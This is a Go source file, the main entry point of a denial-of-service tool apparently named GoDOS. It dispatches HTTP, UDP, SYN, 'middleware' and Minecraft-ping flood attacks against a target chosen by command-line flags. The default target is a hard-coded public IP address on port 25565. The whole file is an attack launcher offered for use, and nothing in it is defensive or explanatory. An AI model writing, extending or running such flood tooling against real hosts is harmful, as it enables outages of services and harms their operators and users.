package main

import (
	"flag"
	"fmt"
	"os"

	"github.com/cowsaymoe/GoDOS/pkg/httpFlood"
	mcPing "github.com/cowsaymoe/GoDOS/pkg/mcPing"
	middlewareFlood "github.com/cowsaymoe/GoDOS/pkg/middlewareFlood"
	synFlood "github.com/cowsaymoe/GoDOS/pkg/syn_flood"
	udpFlood "github.com/cowsaymoe/GoDOS/pkg/udp_flood"
)

func main() {
	attackmethod := flag.String("m", "MCPING", "Attack method")
	target := flag.String("t", "34.121.53.126", "Target")
	port := flag.Int("p", 25565, "Port")
	httpmethod := flag.String("ht", "GET", "HTTP method")
	duration := flag.Int("d", 60, "Duration in seconds to run attack")
	reqsize := flag.Int("s", 10, "Request size")
	threads := flag.Int("c", 4, "Number of threads")
	middlewareHosts := flag.String("mh", "ips.txt", "Middleware hosts file")
	flag.Parse()

	fmt.Println("Running attack on", *target, "with", *duration, "requests")

	// check for attack type
	if *attackmethod == "HTTP" {
		httpFlood.HTTPflood(*target, *httpmethod, *reqsize, *threads, *duration)
	} else if *attackmethod == "UDP" {
		udpFlood.DOS(*target, *threads, *duration)
	} else if *attackmethod == "SYN" {
		synFlood.DOS(*target, *port, *threads, *reqsize, *duration)
	} else if *attackmethod == "MIDDLEWARE" {
		middlewareFlood.DOS(*target, *port, *threads, *middlewareHosts, *duration)
	} else if *attackmethod == "MCPING" {
		mcPing.DOS(*target, *port, *threads, *duration)
	} else {
		print("Invalid attack type")
		os.Exit(1)
	}
}
